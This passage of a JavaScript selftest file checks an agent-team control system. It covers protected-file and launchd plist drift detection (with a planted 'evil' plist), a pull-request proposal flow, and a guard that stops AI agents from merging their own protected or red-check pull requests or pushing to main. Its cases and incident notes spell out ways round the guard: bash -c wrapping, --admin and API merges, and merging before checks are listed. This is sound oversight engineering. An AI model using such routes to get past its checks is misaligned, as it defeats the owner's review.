  return clean.length === 0 && behind.length === 0 && bc.drift.length === 0 && tampered.join() === 'hook-differs-from-approved archestack-routine-guard.mjs' && missing.some((x) => /^hook-missing archestack-protected-lib.mjs/.test(x));
})());
ok('tier B drift: the launchd plists must match install-ticks.sh on origin/main: a changed argument, an extra key, an unknown tick and a missing one are drift', (() => {
  const { W } = mkRepo();
  const h = join(T, 'plisthome');
  const dir = join(h, 'Library/LaunchAgents');
  const k = () => PL.drift(W, { home: h }).filter((d) => /^plist-/.test(d.kind)).map((d) => `${d.kind} ${d.file.split('/').pop()}`);
  const miss = k();
  wf(dir, 'com.archestack.tick.archestack-autopilot-20m.plist', TICKPLIST());
  const clean = k();
  wf(dir, 'com.archestack.tick.archestack-autopilot-20m.plist', TICKPLIST('<string>--max-running</string><string>9</string>'));
  const arg = k();
  wf(dir, 'com.archestack.tick.archestack-autopilot-20m.plist', TICKPLIST().replace('<key>RunAtLoad</key>', '<key>WatchPaths</key><array><string>/x</string></array><key>RunAtLoad</key>'));
  const key = k();
  wf(dir, 'com.archestack.tick.archestack-autopilot-20m.plist', TICKPLIST());
  wf(dir, 'com.archestack.tick.evil.plist', TICKPLIST('', 'com.archestack.tick.evil', 'evil', ''));
  const unknown = k();
  return miss.join() === 'plist-missing com.archestack.tick.archestack-autopilot-20m.plist' && clean.length === 0 && arg.join() === 'plist-changed com.archestack.tick.archestack-autopilot-20m.plist' && key.join() === 'plist-changed com.archestack.tick.archestack-autopilot-20m.plist' && unknown.join() === 'plist-new com.archestack.tick.evil.plist';
})());
ok('tier B: closure gap found when a fence file imports an unprotected file', PL.closureGaps(FR).some((x) => x.includes('helper.mjs')));
ok('tier B: wiring names the tools a matcher misses, and a missing registration', (() => {
  const s = join(T, 'settings.json');
  const set = (m) => writeFileSync(s, JSON.stringify({ hooks: { PreToolUse: [{ matcher: m, hooks: [{ type: 'command', command: 'node ~/.claude/hooks/archestack-routine-guard.mjs' }] }] } }));
  set('Bash');
  const a = PL.wiring(s).map((x) => x.detail).join(' ');
  set('Bash|Monitor|Edit|Write|MultiEdit|NotebookEdit|WebFetch|WebSearch|Agent|Task|mcp__.*');
  const b = PL.wiring(s);
  writeFileSync(s, '{}');
  return /Edit/.test(a) && /WebFetch/.test(a) && b.length === 0 && PL.wiring(s)[0]?.kind === 'guard-not-registered';
})());
const GOODSET = join(T, 'settings-good.json'); // the machine's own ~/.claude/settings.json must not decide a case
writeFileSync(GOODSET, JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash|Monitor|Edit|Write|MultiEdit|NotebookEdit|WebFetch|WebSearch|Agent|Task|mcp__.*', hooks: [{ type: 'command', command: 'node ~/.claude/hooks/archestack-routine-guard.mjs' }] }] } }));
const PMHOME = join(T, 'pm-home'); // a home where the approved hooks and ticks are installed: check sees only what a case changes
wf(PMHOME, '.claude/hooks/archestack-routine-guard.mjs', BASEFILES['scripts/quality/guard.mjs']);
wf(PMHOME, '.claude/hooks/archestack-protected-lib.mjs', BASEFILES['scripts/quality/protected-lib.mjs']);
wf(PMHOME, 'Library/LaunchAgents/com.archestack.tick.archestack-autopilot-20m.plist', TICKPLIST());
const pm = (argv, extra = {}) => spawnSync('node', [join(Q, 'protected.mjs'), ...argv], { encoding: 'utf8', env: { ...env, ARCHESTACK_SETTINGS: GOODSET, ARCHESTACK_HOOK_HOME: PMHOME, ...extra } });
const ghCalls = () => (existsSync(GH_LOG) ? readFileSync(GH_LOG, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)) : []);
const ghReset = (state) => { rmSync(GH_LOG, { force: true }); writeFileSync(GH_STATE, JSON.stringify(state ?? { refs: {}, prs: [], n: 0, files: {} })); };
const cp = (name, text) => { const f = join(T, name); writeFileSync(f, text); return f; };
ok('protected.mjs: the snapshot, approve and apply are gone: no key, no snapshot file', (() => {
  const a = pm(['approve', '--root', FR]);
  const b = pm(['apply', 'p1', '--root', FR]);
  return a.status === 2 && b.status === 2 && /usage/.test(a.stderr) && !('snapshot' in PL) && !('loadApproved' in PL) && !('approvedPath' in PL) && !/needHuman|isTTY/.test(readFileSync(join(Q, 'protected.mjs'), 'utf8'));
})());
{
  const { O, W } = mkRepo();
  ok('protected.mjs: check lists drift from origin/main and exits 1 with the way out; clean exits 0; BEHIND is reported but is not drift', (() => {
    const clean = pm(['check', '--root', W]);
    wf(W, 'scripts/quality/tick.mjs', '// drifted\n');
    const r = pm(['check', '--root', W]);
    git0(W, 'checkout', '-q', '--', '.');
    mergeUpstream(O, 'scripts/quality/tick.mjs', '// tick v2 merged\n');
    git0(W, 'fetch', '-q', 'origin');
    const beh = pm(['check', '--root', W]);
    return clean.status === 0 && /clean/.test(clean.stdout) && r.status === 1 && /^DRIFT changed scripts\/quality\/tick.mjs/m.test(r.stdout) && /propose/.test(r.stdout) && /origin\/main/.test(r.stdout) && beh.status === 0 && /BEHIND/.test(beh.stdout);
  })());
  ok('protected.mjs: check --fetch brings origin/main in first, so a merged pull request is behind, not drift', (() => {
    mergeUpstream(O, 'scripts/quality/guard.mjs', '// guard v3 merged\n');
    const r = pm(['check', '--fetch', '--root', W]);
    return r.status === 0 && /BEHIND/.test(r.stdout) && git0(W, 'rev-parse', 'origin/main') === git0(O, 'rev-parse', 'main');
  })());
}
{
  const { W } = mkRepo();
  ok('protected.mjs: pr-check fails a pull request that changes a protected path unless its branch is proposal/<id>, and says what to do', (() => {
    git0(W, 'checkout', '-q', '-b', 'side');
    wf(W, 'notes.md', 'free two\n');
    git0(W, 'commit', '-qam', 'free');
    const free = pm(['pr-check', '--head', 'feat/x', '--root', W]);
    wf(W, 'scripts/quality/tick.mjs', '// tick on a pr\n');
    git0(W, 'commit', '-qam', 'protected');
    const bad = pm(['pr-check', '--head', 'feat/x', '--root', W]);
    const prop = pm(['pr-check', '--head', 'proposal/x', '--root', W]);
    git0(W, 'checkout', '-q', 'main');
    const byCommit = pm(['pr-check', '--head', 'feat/x', '--commit', 'side', '--root', W]); // the merge commit of a PR, from a checkout that stays on main
    const none = pm(['pr-check', '--head', 'feat/x', '--root', W]);
    return free.status === 0 && bad.status === 1 && /scripts\/quality\/tick.mjs/.test(bad.stdout + bad.stderr) && /propose/.test(bad.stdout + bad.stderr) && /the owner/.test(bad.stdout + bad.stderr) && prop.status === 0 && /the owner merges/.test(prop.stdout) && byCommit.status === 1 && none.status === 0;
  })());
}
{
  const { O, W } = mkRepo();
  ghReset();
  const tickEdit = cp('tick-edit.mjs', '// tick improved\n');
  const tickBad = cp('tick-bad.mjs', '// tick BAD\n');
  const helperEdit = cp('helper-edit.mjs', 'export const a = 1;\n');
  const selfEdit = cp('self-edit.mjs', `${BASEFILES['scripts/quality/selftest.mjs']}ok('new case', true);\n`);
  const docEdit = cp('doc-edit.md', 'routine a, edited\n');
  ok('protected.mjs: propose refuses a change with nothing protected in it (also a selftest-only one: that is Tier A) and a copy equal to origin/main', (() => {
    const a = pm(['propose', 'p0', 't', 'w', `scripts/quality/helper.mjs=${helperEdit}`, '--root', W]);
    const b = pm(['propose', 'p0', 't', 'w', `scripts/quality/selftest.mjs=${selfEdit}`, '--root', W]);
    const c = pm(['propose', 'p0', 't', 'w', `scripts/quality/tick.mjs=${join(W, 'scripts/quality/tick.mjs')}`, '--root', W]);
    return a.status === 2 && /not protected|nothing protected/.test(a.stderr) && b.status === 2 && /nothing protected/.test(b.stderr) && c.status === 2 && /nothing to propose/.test(c.stderr) && ghCalls().length === 0;
  })());
  ok('protected.mjs: propose --dry-run prints the pull request body (what, why, selftest verdict, release prerequisites) and pushes nothing', (() => {
    const r = pm(['propose', 'p1', 'tick tweak', 'saves a call; eff_tick_errors down', `scripts/quality/tick.mjs=${tickEdit}`, '--dry-run', '--root', W]);
    return r.status === 0 && /dry run/.test(r.stdout) && /## What/.test(r.stdout) && /tick tweak/.test(r.stdout) && /## Why, metric, risk/.test(r.stdout) && /saves a call/.test(r.stdout) && /PASS/.test(r.stdout) && /## Release prerequisites/.test(r.stdout) && /scripts\/quality\/tick.mjs.*\(protected\)/.test(r.stdout) && ghCalls().length === 0;
  })());
  ok('protected.mjs: propose pushes ONE commit on top of origin/main that changes exactly the named files (also in a new folder), leaves the checkout, its index and HEAD untouched, and opens one pull request', (() => {
    const head = git0(W, 'rev-parse', 'HEAD');
    const baseSha = git0(O, 'rev-parse', 'main');
    const r = pm(['propose', 'p1', 'tick tweak', 'saves a call; eff_tick_errors down', `scripts/quality/tick.mjs=${tickEdit}`, `agent-team/routines/a.md=${docEdit}`, `scripts/quality/selftest.mjs=${selfEdit}`, `.github/workflows/p.yml=${cp('p.yml', 'name: p\\n')}`, '--root', W]);
    const create = ghCalls().find((x) => x.a[0] === 'pr' && x.a[1] === 'create');
    const tidy = git0(W, 'status', '--porcelain') === '' && git0(W, 'rev-parse', 'HEAD') === head && git0(W, 'diff', '--cached', '--stat') === '';
    const files = git0(O, 'diff', '--name-only', 'main', 'proposal/p1').split('\n').sort().join();
    const show = (f) => spawnSync('git', ['show', `proposal/p1:${f}`], { cwd: O, encoding: 'utf8' }).stdout;
    return r.status === 0 && git0(O, 'rev-parse', 'proposal/p1^') === baseSha && git0(O, 'rev-list', '--count', 'main..proposal/p1') === '1' && files === '.github/workflows/p.yml,agent-team/routines/a.md,scripts/quality/selftest.mjs,scripts/quality/tick.mjs'
      && show('scripts/quality/tick.mjs') === '// tick improved\n' && show('.github/workflows/p.yml') === 'name: p\\n' && show('notes.md') === 'free\n' && /^chore: tick tweak/.test(git0(O, 'log', '-1', '--format=%s', 'proposal/p1')) && /saves a call/.test(git0(O, 'log', '-1', '--format=%b', 'proposal/p1'))
      && create && !create.a.includes('--draft') && create.a.includes('proposal/p1') && create.a.includes('main') && /PASS/.test(create.a[create.a.indexOf('--body') + 1]) && /Release prerequisites/.test(create.a[create.a.indexOf('--body') + 1]) && tidy && /pull\/1/.test(r.stdout);
  })());
  ok('protected.mjs: the same id again replaces the branch (one commit on main, new title) and updates the same pull request, it does not open a second one', (() => {
    rmSync(GH_LOG, { force: true });
    const r = pm(['propose', 'p1', 'tick tweak v2', 'better', `scripts/quality/tick.mjs=${cp('tick-edit2.mjs', '// tick improved again\n')}`, '--root', W]);
    const calls = ghCalls();
    return r.status === 0 && git0(O, 'rev-list', '--count', 'main..proposal/p1') === '1' && git0(O, 'log', '-1', '--format=%s', 'proposal/p1') === 'chore: tick tweak v2' && git0(O, 'diff', '--name-only', 'main', 'proposal/p1') === 'scripts/quality/tick.mjs' && calls.some((x) => x.a[0] === 'pr' && x.a[1] === 'edit') && !calls.some((x) => x.a[0] === 'pr' && x.a[1] === 'create');
  })());
  ok('protected.mjs: a change that turns the selftest red becomes a draft pull request that shows the failing lines; fixing it with the same id marks it ready', (() => {
    rmSync(GH_LOG, { force: true });
    const r = pm(['propose', 'p2', 'bad tick', 'x', `scripts/quality/tick.mjs=${tickBad}`, '--root', W]);
    const create = ghCalls().find((x) => x.a[0] === 'pr' && x.a[1] === 'create');
    const body = create?.a[create.a.indexOf('--body') + 1] ?? '';
    rmSync(GH_LOG, { force: true });
    const fixed = pm(['propose', 'p2', 'bad tick', 'x', `scripts/quality/tick.mjs=${tickEdit}`, '--root', W]);
    const ready = ghCalls().find((x) => x.a[0] === 'pr' && x.a[1] === 'ready');
    return r.status === 1 && create?.a.includes('--draft') && /FAIL/.test(body) && /tick is clean/.test(body) && fixed.status === 0 && ready && !ready.a.includes('--undo');
  })());
  ok('protected.mjs: an origin/main that is red already does not turn a harmless proposal into a draft', (() => {
    const { O: O2, W: W2 } = mkRepo({ ...BASEFILES, 'scripts/quality/tick.mjs': '// tick BAD\n' });
    ghReset();
    const r = pm(['propose', 'p3', 'guard tweak', 'x', `scripts/quality/guard.mjs=${cp('guard-edit.mjs', '// guard v1b\n')}`, '--root', W2]);
    const create = ghCalls().find((x) => x.a[0] === 'pr' && x.a[1] === 'create');
    return O2 && r.status === 0 && create && !create.a.includes('--draft') && /already red/.test(create.a[create.a.indexOf('--body') + 1]);
  })());
}

{
  const tickEdit = cp('tick-edit-nm.mjs', '// tick improved\n');
  ok('protected.mjs: the scratch export the selftest runs in gets the checkout\'s node_modules (R-20261129-1: a case that imports a package crashed there and every proposal read "origin/main already red")', (() => {
    const { W: W2 } = mkRepo({ ...BASEFILES, 'scripts/quality/selftest.mjs': "import { existsSync } from 'node:fs';\nconst ok = existsSync(new URL('../../node_modules/dep/index.js', import.meta.url));\nconsole.log(`${ok ? 'ok  ' : 'FAIL'} dep is importable from the export`);\nprocess.exit(ok ? 0 : 1);\n" });
    wf(W2, 'node_modules/dep/index.js', 'export {};\n'); // untracked, as a real checkout's node_modules is
    const r = pm(['propose', 'pn', 't', 'w', `scripts/quality/tick.mjs=${tickEdit}`, '--dry-run', '--root', W2]);
    return r.status === 0 && /PASS/.test(r.stdout) && !/already red/.test(r.stdout);
  })());
}
{
  const { O, W } = mkRepo();
  ghReset({ refs: {}, prs: [{ number: 7, url: 'https://github.com/o/r/pull/7', isDraft: true, headRefName: 'proposal/waits', title: 'chore: waits' }, { number: 8, url: 'https://github.com/o/r/pull/8', isDraft: false, headRefName: 'feat/other', title: 'feat: other' }], n: 0, files: {} });
  const props = join(T, 'proposals');
  mkdirSync(props, { recursive: true });
  ok('protected.mjs: list shows the open proposal pull requests (draft marked) and an old-flow patch with the command that turns it into one', (() => {
    writeFileSync(join(props, 'old-1.patch'), 'x');
    writeFileSync(join(props, 'old-1.md'), '# old-1: t\n');
    const r = pm(['list', '--root', W]);
    rmSync(join(props, 'old-1.patch'));
    rmSync(join(props, 'old-1.md'));
    return r.status === 0 && /waits\s+#7 DRAFT.*pull\/7/.test(r.stdout) && !/feat\/other|pull\/8/.test(r.stdout) && /old-1.*migrate old-1/.test(r.stdout);
  })());
  ok('protected.mjs: migrate turns an old-flow patch into a proposal pull request and removes the patch; a patch that no longer applies is refused', (() => {
    ghReset();
    const pair = join(T, 'migpair');
    wf(pair, 'a/scripts/quality/tick.mjs', '// tick\n');
    wf(pair, 'b/scripts/quality/tick.mjs', '// tick from a patch\n');
    const diff = spawnSync('git', ['diff', '--no-index', '--no-color', '--no-prefix', 'a/scripts/quality/tick.mjs', 'b/scripts/quality/tick.mjs'], { cwd: pair, encoding: 'utf8' }).stdout;
    writeFileSync(join(props, 'mig-1.patch'), diff);
    writeFileSync(join(props, 'mig-1.md'), '# mig-1: tick from a patch\n\nfiles: scripts/quality/tick.mjs\n\n## Why, metric, risk\nbecause\n\n## Apply\nx\n');
    writeFileSync(join(props, 'mig-2.patch'), diff.replace('-// tick\n', '-// something else\n'));
    writeFileSync(join(props, 'mig-2.md'), '# mig-2: t\n\nfiles: scripts/quality/tick.mjs\n');
    const r = pm(['migrate', 'mig-1', '--root', W]);
    const create = ghCalls().find((x) => x.a[0] === 'pr' && x.a[1] === 'create');
    const bad = pm(['migrate', 'mig-2', '--root', W]);
    return r.status === 0 && create && create.a.includes('proposal/mig-1') && !existsSync(join(props, 'mig-1.patch')) && !existsSync(join(props, 'mig-1.md')) && /because/.test(create.a[create.a.indexOf('--body') + 1]) && bad.status === 2 && /no longer applies/.test(bad.stderr) && existsSync(join(props, 'mig-2.patch')) && O;
  })());
}
ok('protected.mjs: refresh-hooks installs the guard and its lib from origin/main whatever the checkout holds, and does nothing when they are in place', (() => {
  const { O, W } = mkRepo();
  mergeUpstream(O, 'scripts/quality/guard.mjs', '// guard v2 merged\n');
  git0(W, 'fetch', '-q', 'origin');
  wf(W, 'scripts/quality/guard.mjs', '// a local edit nobody approved\n');
  const h = join(T, 'hookhome');
  const a = pm(['refresh-hooks', '--root', W], { ARCHESTACK_HOOK_HOME: h });
  const installed = readFileSync(join(h, '.claude/hooks/archestack-routine-guard.mjs'), 'utf8');
  const lib = readFileSync(join(h, '.claude/hooks/archestack-protected-lib.mjs'), 'utf8');
  const b = pm(['refresh-hooks', '--root', W], { ARCHESTACK_HOOK_HOME: h });
  return a.status === 0 && installed === '// guard v2 merged\n' && lib === '// lib v1\n' && /2 file\(s\) updated/.test(a.stdout) && /0 file\(s\) updated/.test(b.stdout);
})());
// the guard: an agent merges its own pull requests (the owner 2026-10-25) except one that touches a protected path
{
  const { W } = mkRepo();
  const GE = { ARCHESTACK_HQ: W };
  const gm = (command, marker = SHIFT) => g('Bash', { command }, marker, { env: GE });
  ghReset({ refs: {}, prs: [], n: 0, files: { 11: ['notes.md', 'src/x.ts'], 12: ['src/x.ts', 'Scripts/Quality/TICK.mjs'], 13: ['agent-team/routines/new.md'], 14: ['CLAUDE.md'], 15: ['CLAUDE.md'] }, checks: { 11: [{ name: 'check', conclusion: 'SUCCESS' }, { name: 'protected-paths', conclusion: 'SUCCESS' }], 14: [{ name: 'protected-paths', conclusion: 'FAILURE' }], 15: [{ name: 'protected-paths', status: 'IN_PROGRESS', conclusion: '' }] } });
  ok('guard: gh-archestack pr merge is refused for a pull request that touches a protected path (any case, a protected folder), allowed for any other', gm('gh-archestack pr merge 12 --squash') === 2 && gm('gh-archestack pr merge 13 --squash --delete-branch') === 2 && gm('gh-archestack pr merge 11 --squash') === 0 && gm('gh-archestack pr merge --squash 11') === 0);
  ok('guard: a PR whose protected-paths check is red or unfinished (a safety line cut from a doc touches no listed path) is not merged by an agent; one whose check is green is', gm('gh-archestack pr merge 14 --squash') === 2 && gm('gh-archestack pr merge 15 --squash') === 2 && gm('gh-archestack pr merge 11 --squash') === 0);
  ok('guard: the merge refusal fails closed: a pull request it cannot read, no number, a URL it cannot read; the account-wide --admin and API merges stay refused', gm('gh-archestack pr merge 99 --squash') === 2 && gm('gh-archestack pr merge --squash') === 2 && gm('gh-archestack pr merge https://github.com/o/r/pull/98') === 2 && gm('gh-archestack pr merge 11 --admin') === 2 && gm('gh-archestack api -X PUT repos/o/r/pulls/11/merge') === 2);
  ok('guard: a merge inside bash -c, after cd, or with the repo flag is judged the same; the shift guard does not touch the owner\'s own session', gm("bash -c 'gh-archestack pr merge 12 --squash'") === 2 && gm('cd /tmp && gh-archestack pr merge 12 -R o/r') === 2 && gm('gh-archestack pr merge 12', 'hello') === 0);
  ok('guard: a routine never pushes to main: HEAD:main, main, :main, refs/heads/main, --all, --mirror are refused; a feature or proposal branch passes', ['git-archestack push origin HEAD:main', 'git-archestack push origin main', 'git-archestack push origin +feat/x:refs/heads/main', 'git-archestack push --all origin', 'git-archestack push --mirror', 'git-archestack push origin :main'].every((c) => gm(c) === 2) && ['git-archestack push -u origin feat/x', 'git-archestack push origin proposal/x', 'git-archestack push origin HEAD:feat/x --force-with-lease'].every((c) => gm(c) === 0));
  ok('guard: a routine may run protected.mjs check, propose, migrate and list, never refresh-hooks or the old approve and apply', ['check', 'list', 'migrate p1', 'propose p1 t w scripts/quality/tick.mjs=/tmp/x'].every((s) => gm(`node scripts/quality/protected.mjs ${s}`) === 0) && ['refresh-hooks', 'approve', 'apply p1'].every((s) => gm(`node scripts/quality/protected.mjs ${s}`) === 2));
}
// the merge gate reads the PR from the repo -R/--repo names (studio#743 was read from hq and refused, 2026-11-29)
{
  const { W } = mkRepo();
  const gm = (command) => g('Bash', { command }, SHIFT, { env: { ARCHESTACK_HQ: W } });
  ghReset({ refs: {}, prs: [], n: 0, files: { 'o/studio#743': ['src/a.ts'] }, checks: { 'o/studio#743': [{ name: 'check', conclusion: 'SUCCESS' }] } });
  ok('guard: -R/--repo names the repo the number is read from: a green PR of that repo merges, flag before or after the number; without the flag it is read from hq', gm('gh-archestack pr merge 743 -R o/studio --squash') === 0 && gm('gh-archestack pr merge -R o/studio 743') === 0 && gm('gh-archestack pr merge --repo=o/studio 743') === 0 && gm('gh-archestack pr merge 743 --squash') === 2);
}
// R-20261128-4: #1469 merged with task-standard red; the guard read only protected* checks. Now any check that is not green stops a merge.
{
  const { W } = mkRepo();
  const gm = (command) => g('Bash', { command }, SHIFT, { env: { ARCHESTACK_HQ: W } });
  ghReset({ refs: {}, prs: [], n: 0, files: { 16: ['TASKS.md'], 17: ['TASKS.md'], 18: ['TASKS.md'], 19: ['TASKS.md'] }, checks: { 16: [{ name: 'task-standard', conclusion: 'FAILURE' }], 17: [{ name: 'task-standard', status: 'IN_PROGRESS', conclusion: '' }], 18: [{ name: 'task-standard', conclusion: 'CANCELLED', startedAt: '2026-11-28T10:00:00Z' }, { name: 'task-standard', conclusion: 'SUCCESS', startedAt: '2026-11-28T10:05:00Z', completedAt: '2026-11-28T10:06:00Z' }], 19: [{ name: 'task-standard', conclusion: 'SUCCESS' }] } });
  ok('guard: any red or unfinished check, not only protected-paths, stops a merge; a re-run that went green, or all green, merges', gm('gh-archestack pr merge 16 --squash') === 2 && gm('gh-archestack pr merge 17 --squash') === 2 && gm('gh-archestack pr merge 18 --squash') === 0 && gm('gh-archestack pr merge 19 --squash') === 0);
}
// R-20261128-6: #1484 merged 22 s after a push, before the new head's checks were listed (empty rollup read as green).
{
  const { W } = mkRepo();
  const gm = (command) => g('Bash', { command }, SHIFT, { env: { ARCHESTACK_HQ: W } });
  ghReset({ refs: {}, prs: [], n: 0, files: { 26: ['TASKS.md'], 27: ['TASKS.md'], 28: ['TASKS.md'] }, commitAge: { 26: 22, 27: 600 }, checks: { 26: [], 27: [{ name: 'task-standard', conclusion: 'SUCCESS' }], 28: [{ name: 'task-standard', conclusion: 'SUCCESS' }] } });
  ok('guard: a PR whose newest commit is under 2 min old is not merged (its checks may not be listed yet); an older one with green checks, or an unknown age, merges', gm('gh-archestack pr merge 26 --squash') === 2 && gm('gh-archestack pr merge 27 --squash') === 0 && gm('gh-archestack pr merge 28 --squash') === 0);
}
// the owner 2026-11-22: agents approve their own Tier B proposals once every check is green; the owner reviews after the merge (label owner-review)
{
  const { W } = mkRepo();
  const GE = { ARCHESTACK_HQ: W };
  const gm = (command) => g('Bash', { command }, SHIFT, { env: GE });
  const G2 = [{ name: 'check', conclusion: 'SUCCESS' }, { name: 'protected-paths', conclusion: 'SUCCESS' }];
  ghReset({ refs: {}, prs: [], n: 0, files: { 21: ['scripts/quality/tick.mjs'], 22: ['scripts/quality/tick.mjs'], 23: ['scripts/quality/tick.mjs'], 24: ['scripts/quality/tick.mjs'], 25: ['scripts/quality/tick.mjs'] }, heads: { 21: 'proposal/a', 22: 'proposal/b', 23: 'proposal/c', 24: 'feat/x', 25: 'proposal/e' }, drafts: { 23: true }, checks: { 21: G2, 22: [{ name: 'check', conclusion: 'FAILURE' }, { name: 'protected-paths', conclusion: 'SUCCESS' }], 23: G2, 24: G2, 25: [{ name: 'check', status: 'IN_PROGRESS', conclusion: '' }, { name: 'protected-paths', conclusion: 'SUCCESS' }] } });
  ok('guard: an agent merges a proposal/<id> pull request once every check is green; a red, pending or draft proposal, or a protected change outside a proposal, stays refused', gm('gh-archestack pr merge 21 --merge') === 0 && gm('gh-archestack pr merge 22 --merge') === 2 && gm('gh-archestack pr merge 23 --merge') === 2 && gm('gh-archestack pr merge 24 --merge') === 2 && gm('gh-archestack pr merge 25 --merge') === 2);
  ok('protected.mjs: pr-check passes a proposal that keeps every safety line and selftest case, fails one that cuts a selftest case (the owner merges that one)', (() => {
    git0(W, 'checkout', '-q', '-b', 'prop');
    wf(W, 'scripts/quality/tick.mjs', '// tick improved\n');
    git0(W, 'commit', '-qam', 'tick');
    const keep = pm(['pr-check', '--head', 'proposal/a', '--root', W]);
    wf(W, 'scripts/quality/selftest.mjs', '// emptied\n');
    git0(W, 'commit', '-qam', 'cut');
    const cut = pm(['pr-check', '--head', 'proposal/a', '--root', W]);
    git0(W, 'checkout', '-q', 'main');
    return keep.status === 0 && /owner-review/.test(keep.stdout) && cut.status === 1 && /selftest-case-removed/.test(cut.stdout) && /the owner merges/.test(cut.stdout);
  })());
}
ok('ci: a pull request check runs the BASE branch\'s protected.mjs pr-check on the PR, for every PR (no paths-ignore), and the workflow is itself protected', (() => {
  const wfp = join(ROOT, '.github/workflows/protected-pr.yml');
  const t = existsSync(wfp) ? readFileSync(wfp, 'utf8') : '';
  return /pull_request:/.test(t) && !/paths-ignore/.test(t) && /protected\.mjs pr-check/.test(t) && /ref: \$\{\{ github\.base_ref \}\}/.test(t) && /--head "\$HEAD_REF"/.test(t) && /\.github\/workflows\/protected-pr\.yml/.test(JSON.stringify(realCfg.paths)) && realCfg.base === 'origin/main' && realCfg.repo === 'your-org/ops';
})());
ok('docs: nothing tells an agent or the owner to run the removed protected.mjs apply or approve, or to look for a snapshot', (() => {
  const files = ['agent-team/README.md', 'agent-team/evolve.md', 'agent-team/quality.md', 'agent-team/supervisor.md', 'agent-team/shift.md', 'agent-team/rules.md', 'CLAUDE.md', 'config/protected.json', 'scripts/quality/review.mjs', 'scripts/quality/effectiveness.mjs', 'scripts/quality/eod.mjs', 'scripts/quality/quality.mjs', 'scripts/quality/guard.mjs', 'scripts/quality/protected.mjs', 'scripts/quality/protected-lib.mjs', 'scripts/quality/setup.sh', 'scripts/quality/tick.mjs', 'scripts/agent-team-gate.sh'];
  const bad = files.filter((f) => existsSync(join(ROOT, f)) && /protected\.mjs`?\s+(apply|approve)\b|approved snapshot|the owner's snapshot|protected\.approved/.test(readFileSync(join(ROOT, f), 'utf8')));
  return bad.length === 0 || (console.log(`     still mention the old flow: ${bad.join(', ')}`), false);
})());

// ---- effectiveness.mjs: numbers from sources the graded agents do not write ----
cover('effectiveness.mjs');
const EF = await import(join(Q, 'effectiveness.mjs'));
const tickD = join(T, 'efftick');
const mainRoot = ROOT.replace(/\/\.claude\/worktrees\/.*$/, '');
const slug = mainRoot.replace(/[^A-Za-z0-9]/g, '-');
const metricsHome = join(T, 'mhome');
const proj = join(metricsHome, '.claude/projects', slug);
mkdirSync(tickD, { recursive: true });
mkdirSync(proj, { recursive: true });
const NOW = Date.now();
const at = (h) => new Date(NOW - h * 36e5).toISOString();
const msg = (id, tools, ts) => JSON.stringify({ type: 'assistant', timestamp: ts, message: { id, model: 'claude-sonnet-5-5', usage: { input_tokens: 100, output_tokens: 10, cache_read_input_tokens: 1000, cache_creation_input_tokens: 200 }, content: tools.map((t) => (t === 'Bash:commit' ? { type: 'tool_use', name: 'Bash', input: { command: 'git-archestack commit -m x' } } : { type: 'tool_use', name: t, input: {} })) } });
const mk = (sid, tools, h) => writeFileSync(join(proj, `${sid}.jsonl`), [msg('m1', tools, at(h)), msg('m1', tools, at(h)), msg('m2', [], at(h))].join('\n') + '\n');
const runsOf = (list) => list.map(([sid, h, min, status = 'done']) => ({ sessionId: sid, startedAt: at(h), endedAt: new Date(NOW - h * 36e5 + min * 6e4).toISOString(), status }));
mk('s1', ['Edit'], 5);
mk('s2', ['Read'], 4);
mk('s3', ['Read', 'Bash'], 3);
mk('s4', ['Bash:commit'], 2);
mk('s5', ['Read'], 1);
writeFileSync(join(tickD, 'archestack-autopilot-20m.json'), JSON.stringify({ runs: runsOf([['s1', 5, 20], ['s2', 4, 10], ['s3', 3, 10], ['s4', 2, 30], ['s5', 1, 200, 'killed'], ['old', 40, 10]]) }));
writeFileSync(join(tickD, 'archestack-autopilot-20m.log'), `[${at(2)}] killed pid 1 after 171 min (timeout 170)\n[${at(30)}] killed pid 2 after 171 min\n[${at(2)}] started pid 3\n`);
const em = EF.measure(NOW, 12, { root: join(T, 'effroot'), tickDir: tickD, projects: proj });
ok('effectiveness: sessions in the window, tokens deduped by message id, weighted', em.sessions === 5 && em.tokens_per_session === 1000, `${em.sessions} ${em.tokens_per_session}`);
ok('effectiveness: no-op share counts sessions with no edit, commit or grade (killed ones too)', em.noop_share === 0.6, em.noop_share);
ok('effectiveness: a kill is a FAILED flag and a tick-log error; a 200-minute session is SLOW', em.flags.some((f) => /^FAILED shift/.test(f)) && em.flags.some((f) => /^SLOW shift/.test(f)) && em.tick_errors === 1, em.flags.join('|'));
ok('effectiveness: NOOP needs enough sessions and a share over the limit', em.flags.some((f) => /^NOOP 60%/.test(f)) && !EF.measure(NOW, 1.5, { root: join(T, 'effroot'), tickDir: tickD, projects: proj }).flags.some((f) => /^NOOP/.test(f)));
ok('effectiveness: stale claims are read from TASKS.md started: dates', (() => {
  // Dates relative to NOW: fixed dates went stale on 2026-11-21 (T-2 became older than staleClaimDays) and turned every PR's CI red.
  const day = (n) => new Date(NOW - n * 864e5).toISOString().slice(0, 10);
  const t = `- [~] **T-1 a** · owner: x · started: ${day(11)}\n- [~] **T-2 b** · started: ${day(1)}\n- [ ] **T-3 c** · started: ${day(300)}\n`;
  const r = EF.staleClaims(t, NOW);
  return r.claimed === 2 && r.stale === 1 && r.ids[0] === 'T-1';
})());
ok('effectiveness: a claim with a recent dated note, a standing row and a duty row are not stale; a future check date is no activity', (() => {
  const day = (n) => new Date(NOW - n * 864e5).toISOString().slice(0, 10);
  const t = `- [~] **T-1 a** · step 3 ${day(0)} · started: ${day(30)}\n- [~] **T-2 b** · standing · started: ${day(30)}\n- [~] **T-3 c** · duty in agent-team/schedule.yaml · started: ${day(30)}\n- [~] **T-4 d** · check ${day(-20)} · started: ${day(30)}\n`;
  const r = EF.staleClaims(t, NOW);
  return r.claimed === 4 && r.stale === 1 && r.ids[0] === 'T-4';
})());
ok('effectiveness: a prompt over the weight limit is a PROMPT flag', (() => {
  const big = join(T, 'bigroot');
  mkdirSync(join(big, 'agent-team'), { recursive: true });
  writeFileSync(join(big, 'CLAUDE.md'), 'x'.repeat(50 * 1024));
  return EF.measure(NOW, 12, { root: big, tickDir: tickD, projects: proj }).flags.some((f) => /^PROMPT shift/.test(f));
})());
ok('effectiveness: the digest holds only what the owner must act on, and nothing when clean', (() => {
  const d = EF.digestLines({ driftLines: ['changed x'], patches: [{ id: 'p9', ageH: 50, url: 'https://github.com/o/r/pull/9' }] }, { escalated: ['R-1'] });
